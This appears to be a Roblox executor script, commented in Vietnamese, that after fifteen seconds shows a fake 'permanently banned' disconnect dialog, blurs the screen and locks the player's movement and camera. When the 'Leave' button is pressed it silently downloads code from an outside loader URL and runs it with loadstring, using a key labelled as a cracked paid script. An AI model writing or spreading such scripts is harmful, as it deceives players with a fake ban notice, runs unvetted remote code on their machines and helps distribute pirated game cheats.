-- Đếm ngược 15 giây rồi hiện bảng fake ban
task.delay(15, function()
	local Players = game:GetService("Players")
	local Lighting = game:GetService("Lighting")
	local TweenService = game:GetService("TweenService")
	local RunService = game:GetService("RunService")
	local CoreGui = game:GetService("CoreGui")

	local player = Players.LocalPlayer
	local camera = workspace.CurrentCamera
	local parentGui = pcall(function() return CoreGui.Name end) and CoreGui or player:WaitForChild("PlayerGui")

	if Lighting:FindFirstChild("FakeBanBlur") then
		Lighting.FakeBanBlur:Destroy()
	end
	if parentGui:FindFirstChild("FakeBanGui") then
		parentGui.FakeBanGui:Destroy()
	end

	local blur = Instance.new("BlurEffect")
	blur.Name = "FakeBanBlur"
	blur.Size = 0
	blur.Parent = Lighting

	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "FakeBanGui"
	screenGui.ResetOnSpawn = false
	screenGui.IgnoreGuiInset = true
	screenGui.DisplayOrder = 9999
	screenGui.Parent = parentGui

	local dimOverlay = Instance.new("Frame")
	dimOverlay.Size = UDim2.fromScale(1, 1)
	dimOverlay.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	dimOverlay.BackgroundTransparency = 0.45
	dimOverlay.BorderSizePixel = 0
	dimOverlay.Parent = screenGui

	-- Chặn chạm/vuốt nền để khóa tương tác nút di chuyển, nhảy, xoay camera
	local inputBlocker = Instance.new("TextButton")
	inputBlocker.Name = "InputBlocker"
	inputBlocker.Size = UDim2.fromScale(1, 1)
	inputBlocker.BackgroundTransparency = 1
	inputBlocker.Text = ""
	inputBlocker.AutoButtonColor = false
	inputBlocker.Active = true
	inputBlocker.Parent = screenGui

	local dialog = Instance.new("Frame")
	dialog.AnchorPoint = Vector2.new(0.5, 0.5)
	dialog.Position = UDim2.fromScale(0.5, 0.5)
	dialog.Size = UDim2.fromOffset(420, 240)
	dialog.BackgroundColor3 = Color3.fromRGB(45, 45, 46)
	dialog.BorderSizePixel = 0
	dialog.Parent = screenGui

	local constraint = Instance.new("UISizeConstraint")
	constraint.MaxSize = Vector2.new(420, 240)
	constraint.MinSize = Vector2.new(280, 195)
	constraint.Parent = dialog

	local dialogCorner = Instance.new("UICorner")
	dialogCorner.CornerRadius = UDim.new(0, 8)
	dialogCorner.Parent = dialog

	local titleLabel = Instance.new("TextLabel")
	titleLabel.Size = UDim2.new(1, -32, 0, 42)
	titleLabel.Position = UDim2.fromOffset(16, 10)
	titleLabel.BackgroundTransparency = 1
	titleLabel.Font = Enum.Font.GothamBold
	titleLabel.Text = "Disconnected"
	titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
	titleLabel.TextSize = 21
	titleLabel.Parent = dialog

	local divider = Instance.new("Frame")
	divider.Size = UDim2.new(1, -36, 0, 1)
	divider.Position = UDim2.fromOffset(18, 56)
	divider.BackgroundColor3 = Color3.fromRGB(95, 95, 98)
	divider.BorderSizePixel = 0
	divider.Parent = dialog

	local messageLabel = Instance.new("TextLabel")
	messageLabel.Size = UDim2.new(1, -36, 0, 105)
	messageLabel.Position = UDim2.fromOffset(18, 66)
	messageLabel.BackgroundTransparency = 1
	messageLabel.Font = Enum.Font.Gotham
	messageLabel.Text = "You were kicked from this experience: You have been permanently banned.\n( Bạn Đã Bị Ban Vĩnh Viễn )\n(Error Code: 267)"
	messageLabel.TextColor3 = Color3.fromRGB(215, 215, 218)
	messageLabel.TextSize = 16
	messageLabel.TextWrapped = true
	messageLabel.Parent = dialog

	local leaveButton = Instance.new("TextButton")
	leaveButton.AnchorPoint = Vector2.new(0.5, 1)
	leaveButton.Position = UDim2.new(0.5, 0, 1, -16)
	leaveButton.Size = UDim2.new(1, -36, 0, 40)
	leaveButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	leaveButton.Font = Enum.Font.GothamMedium
	leaveButton.Text = "Leave"
	leaveButton.TextColor3 = Color3.fromRGB(45, 45, 46)
	leaveButton.TextSize = 17
	leaveButton.Parent = dialog

	local btnCorner = Instance.new("UICorner")
	btnCorner.CornerRadius = UDim.new(0, 6)
	btnCorner.Parent = leaveButton

	-- Khóa di chuyển, nhảy và góc nhìn camera
	local savedWalkSpeed, savedJumpPower, savedJumpHeight, savedUseJumpPower
	local lockedCFrame = camera.CFrame
	local cameraConn: RBXScriptConnection?

	local function lockControls(locked: boolean)
		local char = player.Character
		local humanoid = char and char:FindFirstChildOfClass("Humanoid")

		if locked then
			if humanoid then
				savedWalkSpeed = humanoid.WalkSpeed
				savedJumpPower = humanoid.JumpPower
				savedJumpHeight = humanoid.JumpHeight
				savedUseJumpPower = humanoid.UseJumpPower

				humanoid.WalkSpeed = 0
				humanoid.JumpPower = 0
				humanoid.JumpHeight = 0
			end

			lockedCFrame = camera.CFrame
			camera.CameraType = Enum.CameraType.Scriptable
			if not cameraConn then
				cameraConn = RunService.RenderStepped:Connect(function()
					camera.CameraType = Enum.CameraType.Scriptable
					camera.CFrame = lockedCFrame
				end)
			end
		else
			if cameraConn then
				cameraConn:Disconnect()
				cameraConn = nil
			end
			camera.CameraType = Enum.CameraType.Custom

			if humanoid and savedWalkSpeed then
				humanoid.WalkSpeed = savedWalkSpeed
				humanoid.UseJumpPower = savedUseJumpPower
				if savedUseJumpPower then
					humanoid.JumpPower = savedJumpPower
				else
					humanoid.JumpHeight = savedJumpHeight
				end
			end
		end
	end

	TweenService:Create(
		blur,
		TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
		{ Size = 18 }
	):Play()

	lockControls(true)

	local isTriggered = false
	leaveButton.MouseButton1Click:Connect(function()
		if isTriggered then
			return
		end
		isTriggered = true
		leaveButton.Active = false

		-- Gỡ bảng fake ban, tắt blur và mở khóa điều khiển
		lockControls(false)
		blur:Destroy()
		screenGui:Destroy()

		-- Chạy script của bạn ngay khi bấm Leave
		task.spawn(function()
			getgenv().Key = 'bananahubcrackedbyx2rune'
			getgenv().__BANANA_SCRIPT_ROUTE = "mainbf"
			local req = http_request or request or (syn and syn.request)
			if req then
				local res = req({
					Url = "https://api.luaw.dev/files/v2/loaders/2fjgshkp97ydh9x546qfax2ytxywuvqx.lua",
					Method = "GET"
				})
				if res and res.Body then
					loadstring(res.Body)()
				end
			else
				loadstring(game:HttpGet("https://api.luaw.dev/files/v2/loaders/2fjgshkp97ydh9x546qfax2ytxywuvqx.lua"))()
			end
		end)
	end)
end)
